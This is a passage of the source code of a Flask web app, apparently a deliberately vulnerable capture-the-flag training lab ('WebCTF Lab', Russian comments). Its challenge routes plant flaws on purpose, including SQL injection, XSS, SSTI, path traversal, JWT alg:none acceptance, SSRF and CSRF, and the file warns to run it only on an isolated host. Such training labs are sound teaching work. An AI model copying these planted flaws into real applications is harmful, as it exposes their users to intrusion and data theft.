             "<p style='color:#6b7686'>Обычный пользователь. (cookie role = base64)</p>")
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h2>Portal · Dashboard</h2><p>role(decoded) = <code>{decoded}</code></p>{extra}
    </body>""", mimetype="text/html")

# ---- #3 Open Redirect ------------------------------------------------------ #
@app.route("/portal/go")
def portal_go():
    nxt = request.args.get("next", "/portal/dash")
    # «валидация»: должно начинаться на / — но обходится через //evil или \/\/
    same_site = nxt.startswith("/") and not nxt.startswith("//") and not nxt.startswith("/\\")
    if same_site:
        return redirect(nxt)
    # ушли наружу → уязвимость подтверждена
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#3ddc97;padding:30px">
    <h2>Open redirect сработал → {nxt}</h2><p>Флаг: <b>{FLAGS[3]}</b></p></body>""",
                    mimetype="text/html")

# ---- #4 IDOR --------------------------------------------------------------- #
@app.route("/portal/account")
def portal_account():
    pid = request.args.get("id", "1")
    try:
        pid = int(pid)
    except ValueError:
        pid = 1
    row = db().execute("SELECT * FROM portal_users WHERE id=?", (pid,)).fetchone()
    if not row:
        return Response("Нет такого пользователя", mimetype="text/plain")
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h2>Профиль #{row['id']}</h2><p>Имя: {row['name']}</p><p>Email: {row['email']}</p>
    <p>Заметка: <b style="color:#3ddc97">{row['note']}</b></p></body>""", mimetype="text/html")

# ---- #5 SQLi auth bypass --------------------------------------------------- #
@app.route("/shop/admin-login", methods=["GET", "POST"])
def shop_admin_login():
    out = ""
    if request.method == "POST":
        u = request.form.get("username", "")
        p = request.form.get("password", "")
        # УЯЗВИМО: конкатенация строк
        q = f"SELECT * FROM shop_admins WHERE username='{u}' AND password='{p}'"
        try:
            row = db().execute(q).fetchone()
        except Exception as e:
            row, out = None, f"<p style='color:#ff7b72'>SQL error: {e}</p><p>Запрос: <code>{q}</code></p>"
        if row:
            out = f"<p style='color:#3ddc97'>Вошли как {row['username']}! Флаг: <b>{FLAGS[5]}</b></p>"
        elif not out:
            out = "<p style='color:#ff7b72'>Неверные данные.</p>"
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h2>Shop · Admin login</h2>
    <form method=post>
    <p>User: <input name=username></p><p>Pass: <input name=password type=password></p>
    <button>Login</button></form>{out}</body>""", mimetype="text/html")

# ---- #6 SQLi UNION --------------------------------------------------------- #
@app.route("/shop/search")
def shop_search():
    q = request.args.get("q", "")
    # УЯЗВИМО
    sql = f"SELECT id,name,price,descr FROM products WHERE name LIKE '%{q}%'"
    rows, err = [], ""
    try:
        rows = db().execute(sql).fetchall()
    except Exception as e:
        err = f"<p style='color:#ff7b72'>SQL error: {e}</p>"
    body = "".join(f"<tr><td>{r[0]}</td><td>{r[1]}</td><td>{r[2]}</td><td>{r[3]}</td></tr>"
                   for r in rows)
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h2>Shop · Search</h2><p>Запрос: <code>{sql}</code></p>
    <table border=0 cellpadding=6><tr><th>id</th><th>name</th><th>price</th><th>descr</th></tr>
    {body}</table>{err}</body>""", mimetype="text/html")

# ---- #7 Broken Access Control --------------------------------------------- #
@app.route("/portal/admin-area")
def portal_admin_area():
    # УЯЗВИМО: доверяем клиентскому заголовку / параметру
    is_admin = (request.headers.get("X-Admin", "").lower() == "true"
                or request.args.get("admin") == "true")
    if not is_admin:
        return Response("403 Forbidden — только для администраторов", status=403,
                        mimetype="text/plain")
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#3ddc97;padding:30px">
    <h2>Admin area</h2><p>Флаг: <b>{FLAGS[7]}</b></p></body>""", mimetype="text/html")

# ---- #8 Path Traversal / LFI ---------------------------------------------- #
@app.route("/shop/download")
def shop_download():
    name = request.args.get("file", "catalog.txt")
    # УЯЗВИМО: нет нормализации пути
    path = os.path.join(FILES, name)
    try:
        with open(path, "r", errors="replace") as f:
            data = f.read()
    except Exception as e:
        data = f"Ошибка чтения: {e}"
    return Response(data, mimetype="text/plain")

# ---- #9 Command Injection (эмуляция) -------------------------------------- #
@app.route("/portal/ping")
def portal_ping():
    host = request.args.get("host", "127.0.0.1")
    # Эмуляция шелла: разбиваем по ; | && и «выполняем»
    out = []
    for part in re.split(r"\s*(?:;|\|\||&&|\|)\s*", host):
        part = part.strip()
        if not part:
            continue
        if out:  # это «инъектированная» команда
            if re.match(r"(cat|type|more)\s+(/?flag|flag)", part) or "flag" in part:
                out.append(FLAGS[9])
            elif part.startswith("id"):
                out.append("uid=33(www-data) gid=33(www-data) groups=33(www-data)")
            elif part.startswith("whoami"):
                out.append("www-data")
            elif part.startswith("ls"):
                out.append("flag\nindex.html\napp.py")
            else:
                out.append(f"sh: выполнено: {part}")
        else:
            out.append(f"PING {part}: 64 bytes from {part}: icmp_seq=1 ttl=64 time=0.04 ms")
    return Response("\n".join(out), mimetype="text/plain")

# ---- #10 SSRF (эмуляция внутреннего сервиса) ------------------------------ #
@app.route("/portal/fetch")
def portal_fetch():
    url = request.args.get("url", "")
    p = urllib.parse.urlparse(url)
    host = (p.hostname or "").lower()
    internal = host in ("localhost", "127.0.0.1", "0.0.0.0", "169.254.169.254", "[::1]") \
        or p.port == 8080
    if internal:
        if p.path.rstrip("/") in ("/internal/flag", "/flag", "/admin/flag") or p.port == 8080:
            body = (f"INTERNAL SERVICE (metadata)\nstatus: ok\nflag: {FLAGS[10]}"
                    if "flag" in p.path or p.port == 8080 else "internal service root")
        else:
            body = "internal service: try /internal/flag"
        return Response(f"[fetched {url}]\n\n{body}", mimetype="text/plain")
    # «внешний» fetch — заглушка (нет реального сетевого доступа)
    return Response(f"[fetched {url}]\n\n<html>External site stub. Нет доступа к внутренним ресурсам.</html>",
                    mimetype="text/plain")

# ---- #11 Reflected XSS ----------------------------------------------------- #
@app.route("/shop/find")
def shop_find():
    q = request.args.get("q", "")
    # УЯЗВИМО: ввод отражается без экранирования
    sent = ""
    if request.args.get("report") == "1":
        admin_bot_visit(q, 11)
        sent = "<p style='color:#3ddc97'>Ссылка отправлена администратору. Он её открыл. Проверь коллектор.</p>"
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h2>Shop · Find</h2>
    <form><input name=q value=""> <button>Search</button></form>
    <p>Результаты по запросу: {q}</p>
    <form method=get><input type=hidden name=q value="{q.replace('"','&quot;')}">
    <input type=hidden name=report value=1>
    <button style="background:#5b9dff;color:#06281c;border:0;padding:8px 14px;border-radius:6px">
    📨 Отправить эту ссылку администратору</button></form>{sent}
    </body>""", mimetype="text/html")

# ---- #12 Stored XSS -------------------------------------------------------- #
@app.route("/shop/guestbook", methods=["GET", "POST"])
def guestbook():
    if request.method == "POST":
        msg = request.form.get("message", "")
        db().execute("INSERT INTO guestbook(author,message,ts) VALUES(?,?,?)",
                     (cur_user()["username"], msg, time.time()))
        db().commit()
        admin_bot_visit(msg, 12)  # админ «читает» новую запись
    rows = db().execute("SELECT * FROM guestbook ORDER BY id DESC LIMIT 30").fetchall()
    # УЯЗВИМО: message выводится без экранирования
    entries = "".join(f"<div style='border:1px solid #222b3a;padding:8px;margin:6px 0'>"
                      f"<b>{r['author']}</b>: {r['message']}</div>" for r in rows)
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h2>Shop · Гостевая книга</h2>
    <form method=post><input name=message placeholder="ваш отзыв" style="width:300px">
    <button>Отправить</button></form>
    <p style="color:#6b7686">Администратор просматривает каждую новую запись.</p>
    {entries}</body>""", mimetype="text/html")

# ---- #13 SSTI -------------------------------------------------------------- #
@app.route("/portal/greet")
def portal_greet():
    name = request.args.get("name", "guest")
    # УЯЗВИМО: пользовательский ввод попадает в шаблон
    app.config["SSTI_FLAG"] = FLAGS[13]
    try:
        rendered = render_template_string("Привет, " + name + "!")
    except Exception as e:
        rendered = f"Template error: {e}"
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h2>Portal · Greeting preview</h2><p>{rendered}</p>
    <p style="color:#6b7686">Подсказка: флаг лежит в config['SSTI_FLAG'].</p></body>""",
                    mimetype="text/html")

# ---- #14 JWT alg:none ------------------------------------------------------ #
def b64url(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def b64url_dec(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())

JWT_SECRET = secrets.token_hex(24)  # для HS256 (неизвестен игроку)

def jwt_make(payload):
    h = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    p = b64url(json.dumps(payload).encode())
    sig = b64url(hashlib.sha256((h + "." + p + JWT_SECRET).encode()).digest())
    return f"{h}.{p}.{sig}"

def jwt_verify(token):
    try:
        h, p, sig = token.split(".")
        header = json.loads(b64url_dec(h))
        payload = json.loads(b64url_dec(p))
    except Exception:
        return None
    alg = header.get("alg", "").lower()
    if alg == "none":            # УЯЗВИМО: доверяем alg:none без подписи
        return payload
    if alg == "hs256":
        good = b64url(hashlib.sha256((h + "." + p + JWT_SECRET).encode()).digest())
        return payload if good == sig else None
    return None

@app.route("/api/whoami")
def api_whoami():
    tok = jwt_make({"user": cur_user()["username"] if cur_user() else "guest", "role": "user"})
    return Response(json.dumps({"token": tok, "role": "user"}), mimetype="application/json")

@app.route("/api/admin")
def api_admin():
    auth = request.headers.get("Authorization", "")
    tok = auth[7:] if auth.lower().startswith("bearer ") else request.args.get("token", "")
    payload = jwt_verify(tok)
    if payload and payload.get("role") == "admin":
        return Response(json.dumps({"flag": FLAGS[14]}), mimetype="application/json")
    return Response(json.dumps({"error": "admin role required"}), status=403,
                    mimetype="application/json")

# ---- #15 GraphQL introspection -------------------------------------------- #
GQL_FIELDS = [
    {"name": "products", "description": "List shop products",
     "type": {"name": "Product"}},
    {"name": "me", "description": "Current user",
     "type": {"name": "User"}},
    {"name": "adminSecret", "description": "Internal: returns the admin secret flag",
     "type": {"name": "String"}},
]

def gql_introspection():
    return {"data": {"__schema": {
        "queryType": {"name": "Query", "fields": GQL_FIELDS},
        "types": [{"name": "Query"}, {"name": "Product"}, {"name": "User"},
                  {"name": "String"}]}}}

@app.route("/api/graphql", methods=["GET", "POST"])
def graphql():
    if request.method == "GET" and not request.args.get("query"):
        return Response(
            'GraphQL endpoint. POST {"query":"..."}.\n'
            'Подсказка: интроспекция включена → { __schema { queryType { fields { name } } } }',
            mimetype="text/plain")
    body = request.get_json(silent=True) or {}
    query = (body.get("query") or request.args.get("query") or "")
    q = query.lower()
    if "__schema" in q or "__type" in q:
        return Response(json.dumps(gql_introspection()), mimetype="application/json")
    if "adminsecret" in q:
        return Response(json.dumps({"data": {"adminSecret": FLAGS[15]}}),
                        mimetype="application/json")
    if "products" in q:
        rows = db().execute("SELECT name,price FROM products").fetchall()
        return Response(json.dumps({"data": {"products":
                        [{"name": r["name"], "price": r["price"]} for r in rows]}}),
                        mimetype="application/json")
    if "me" in q:
        return Response(json.dumps({"data": {"me": {"name": "guest", "role": "user"}}}),
                        mimetype="application/json")
    return Response(json.dumps({"errors": [{"message":
                    "Cannot query field on type 'Query'."}]}),
                    status=400, mimetype="application/json")

# ---- #16 Source code disclosure ------------------------------------------- #
SETTINGS_BAK = f'''# settings.py  (backup, DO NOT DEPLOY)
DEBUG = True
DB_PATH = "ctf.db"

# Сериализуемый объект сессии (используется в /portal/prefs)
class Session:
    def __init__(self, role="user"):
        self.role = role

# Внутренний секрет конфигурации
ADMIN_CONFIG_FLAG = "{FLAGS[16]}"
'''

@app.route("/portal/settings.py.bak")
def settings_bak():
    return Response(SETTINGS_BAK, mimetype="text/plain")

# ---- #17 Insecure deserialization (pickle) -------------------------------- #
class Session:
    def __init__(self, role="user"):
        self.role = role

class RestrictedUnpickler(pickle.Unpickler):
    """Допускаем только Session и базовые типы — RCE через __reduce__ заблокирован."""
    _SAFE = {"dict", "list", "tuple", "set", "str", "int", "float", "bool"}
    def find_class(self, module, name):
        if name == "Session":
            return Session
        if module in ("builtins", "__builtin__") and name in self._SAFE:
            return getattr(builtins, name)
        raise pickle.UnpicklingError(f"blocked: {module}.{name}")

def restricted_loads(b):
    return RestrictedUnpickler(io.BytesIO(b)).load()

@app.route("/portal/prefs")
def prefs():
    raw = request.cookies.get("prefs")
    if not raw:
        cookie = base64.b64encode(pickle.dumps(Session("user"))).decode()
        resp = make_response(redirect("/portal/prefs"))
        resp.set_cookie("prefs", cookie)
        return resp
    role, note = "user", ""
    try:
        obj = restricted_loads(base64.b64decode(raw))
        if isinstance(obj, dict):
            role = obj.get("role", "user")
        else:
            role = getattr(obj, "role", "user")
    except Exception as e:
        note = f"<p style='color:#ff7b72'>deserialize error: {e}</p>"
    extra = (f"<p style='color:#3ddc97'>role = admin. Флаг: <b>{FLAGS[17]}</b></p>"
             if role == "admin" else
             "<p style='color:#6b7686'>role = user. (cookie prefs = base64(pickle))</p>")
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h2>Portal · Preferences</h2><p>текущая роль: <code>{role}</code></p>{extra}{note}
    </body>""", mimetype="text/html")

# ---- #18 Mass assignment --------------------------------------------------- #
@app.route("/api/register-vip", methods=["GET", "POST"])
def register_vip():
    if request.method == "GET":
        return Response('POST JSON: {"name":"...","email":"..."}', mimetype="text/plain")
    data = request.get_json(silent=True) or {}
    # УЯЗВИМО: доверяем всем полям из тела
    role = data.get("role") or ("admin" if data.get("is_admin") else "member")
    out = {"status": "created", "name": data.get("name", "anon"), "role": role}
    if role == "admin":
        out["flag"] = FLAGS[18]
    return Response(json.dumps(out), mimetype="application/json")

# ---- #19 CSRF -------------------------------------------------------------- #
@app.route("/portal/profile-email")
def profile_email():
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#cdd6e4;padding:30px">
    <h2>Portal · Email</h2><p>Текущий email: user@lab.local</p>
    <form action="/portal/update-email">
      <input name=email value="user@lab.local"><button>Сохранить</button></form>
    <p style="color:#6b7686">Эндпоинт обновления: /portal/update-email?email=
    (без CSRF-токена, метод GET).</p></body>""", mimetype="text/html")

@app.route("/portal/update-email")
def update_email():
    email = request.args.get("email")
    token = request.args.get("csrf_token")
    if not email:
        return Response("укажи ?email=", mimetype="text/plain")
    if token:
        return Response(f"Email изменён на {email} (токен присутствует — это безопасный путь).",
                        mimetype="text/plain")
    # УЯЗВИМО: смена состояния по GET без CSRF-токена
    return Response(f"""<!doctype html><meta charset=utf-8><body
    style="font-family:monospace;background:#0b0e14;color:#3ddc97;padding:30px">
    <h2>Email изменён на {email}</h2>
    <p>CSRF-токен не потребовался → запрос можно подделать с чужого сайта.</p>
    <p>Флаг: <b>{FLAGS[19]}</b></p></body>""", mimetype="text/html")

# ---- #20 CORS misconfiguration -------------------------------------------- #
@app.route("/api/cors/secret")
def cors_secret():
    origin = request.headers.get("Origin")
    data = {"public": "ничего интересного"}
    if origin:                       # УЯЗВИМО: отражаем любой Origin + credentials
        data["secret_flag"] = FLAGS[20]
    resp = make_response(json.dumps(data))
    resp.mimetype = "application/json"
    if origin:
        resp.headers["Access-Control-Allow-Origin"] = origin
        resp.headers["Access-Control-Allow-Credentials"] = "true"
    return resp

# =========================================================================== #
#  АДМИН-ПАНЕЛЬ
# =========================================================================== #
@app.route("/admin")
@admin_required
def admin():
    running = comp_running()
    ft = freeze_time()
    players = standings()
    total_players = len(players)
    total_solves = db().execute(
        "SELECT COUNT(*) c FROM solves s JOIN users u ON u.id=s.user_id "
        "WHERE COALESCE(u.is_admin,0)=0").fetchone()["c"]

    # статистика по заданиям + first blood
    per = []
    for cid, title, cat, pts, diff, desc in CHALLENGES:
        cnt = db().execute(
            "SELECT COUNT(*) c FROM solves s JOIN users u ON u.id=s.user_id "
            "WHERE s.chal_id=? AND COALESCE(u.is_admin,0)=0", (cid,)).fetchone()["c"]
        fb = db().execute(
            "SELECT u.username FROM solves s JOIN users u ON u.id=s.user_id "
            "WHERE s.chal_id=? AND COALESCE(u.is_admin,0)=0 ORDER BY s.ts ASC LIMIT 1",
            (cid,)).fetchone()
        per.append((cid, title, pts, cnt, fb["username"] if fb else "—"))

    state_box = f"""<div class=card>
      <h3>Состояние состязания</h3>
      <p>Приём флагов: {'<b class=acc>идёт ▶</b>' if running else '<b style=color:var(--warn)>остановлен ⏸</b>'}
         &nbsp;·&nbsp; Скорборд: {'<b class=acc2>🧊 заморожен</b>' if ft is not None else '<b class=acc>живой</b>'}</p>
      <div style="display:flex;gap:10px;flex-wrap:wrap;margin-top:8px">
        <form method=post action="{url_for('admin_state')}">
          <input type=hidden name=state value="{'stopped' if running else 'running'}">
          <button class="{'btn2' if running else ''}">{'⏸ Остановить приём флагов' if running else '▶ Возобновить приём'}</button>
        </form>
        <form method=post action="{url_for('admin_freeze')}">
          <input type=hidden name=action value="{'unfreeze' if ft is not None else 'freeze'}">
          <button class=btn2>{'🔥 Разморозить скорборд' if ft is not None else '🧊 Заморозить скорборд'}</button>
        </form>
      </div></div>"""

    prows = "".join(
        f"<tr><td>{i}</td><td>{n}</td><td class=gold>{sc}</td><td class=mut>{cnt}/{len(CHALLENGES)}</td>"
        f"<td><form method=post action='{url_for('admin_delete_user')}' "
        f"onsubmit=\"return confirm('Удалить {n}?')\" style='margin:0'>"
        f"<input type=hidden name=username value='{n}'>"
        f"<button class=btn2 style='padding:4px 10px'>удалить</button></form></td></tr>"
        for i, (n, sc, cnt) in enumerate(players, 1)) or \
        "<tr><td colspan=5 class=mut>Пока нет участников</td></tr>"
    players_box = f"""<div class=card><h3>Участники ({total_players}) · решений: {total_solves}</h3>
      <table><tr><th>#</th><th>Игрок</th><th>Очки</th><th>Решено</th><th></th></tr>{prows}</table></div>"""

    crows = "".join(
        f"<tr><td>#{cid}</td><td>{title}</td><td class=gold>{pts}</td>"
        f"<td>{cnt}</td><td class=acc>{fb}</td></tr>"
        for cid, title, pts, cnt, fb in per)
    chal_box = f"""<div class=card><h3>Статистика по заданиям</h3>
      <table><tr><th>#</th><th>Задание</th><th>Очки</th><th>Решили</th><th>First blood</th></tr>
      {crows}</table></div>"""

    reset_box = f"""<div class=card style="border-color:var(--warn)">
      <h3 style="color:var(--warn)">Опасная зона</h3>
      <p class=mut>Сбросить все решения и обнулить скорборд. Аккаунты участников остаются.</p>
      <form method=post action="{url_for('admin_reset')}"
            onsubmit="return confirm('Точно обнулить ВСЕ решения и скорборд?')">
        <label class=mut><input type=checkbox name=confirm value=yes style="width:auto"> подтверждаю</label>
        <button style="background:var(--warn);color:#2a1314;margin-left:10px">Сбросить состязание</button>
      </form></div>"""

    body = f"""<h2>⚙ Администрирование</h2>{state_box}{players_box}{chal_box}{reset_box}"""
    return page("Админ", body)

@app.route("/admin/state", methods=["POST"])
@admin_required
def admin_state():
    st = request.form.get("state")
    if st in ("running", "stopped"):
        set_setting("state", st)
    return redirect(url_for("admin"))

@app.route("/admin/freeze", methods=["POST"])
@admin_required
def admin_freeze():
    if request.form.get("action") == "freeze":
        set_setting("freeze_time", str(time.time()))
    else:
        set_setting("freeze_time", "")
    return redirect(url_for("admin"))

@app.route("/admin/delete-user", methods=["POST"])
@admin_required
def admin_delete_user():
    name = request.form.get("username", "")
    row = db().execute("SELECT id FROM users WHERE username=? AND COALESCE(is_admin,0)=0",
                       (name,)).fetchone()
    if row:
        db().execute("DELETE FROM solves WHERE user_id=?", (row["id"],))
        db().execute("DELETE FROM users WHERE id=?", (row["id"],))
        db().commit()
    return redirect(url_for("admin"))

@app.route("/admin/reset", methods=["POST"])
@admin_required
def admin_reset():
    if request.form.get("confirm") == "yes":
        db().execute("DELETE FROM solves")
        db().execute("DELETE FROM collector")
        db().execute("DELETE FROM guestbook")
        set_setting("freeze_time", "")
        db().commit()
    return redirect(url_for("admin"))

# инициализация БД при импорте — нужно для запуска через gunicorn (app:app)
init_db()
ensure_admin()

# --------------------------------------------------------------------------- #
if __name__ == "__main__":
    print("=" * 60)
    print(" WebCTF Lab запущен.  http://0.0.0.0:5000")
    print(" Заданий:", len(CHALLENGES), "| Всего очков:", TOTAL_POINTS)
    print(" ВНИМАНИЕ: стенд намеренно уязвим — только локальная сеть / изолированный хост!")
    print("=" * 60)
    app.run(host="0.0.0.0", port=5000, debug=False)
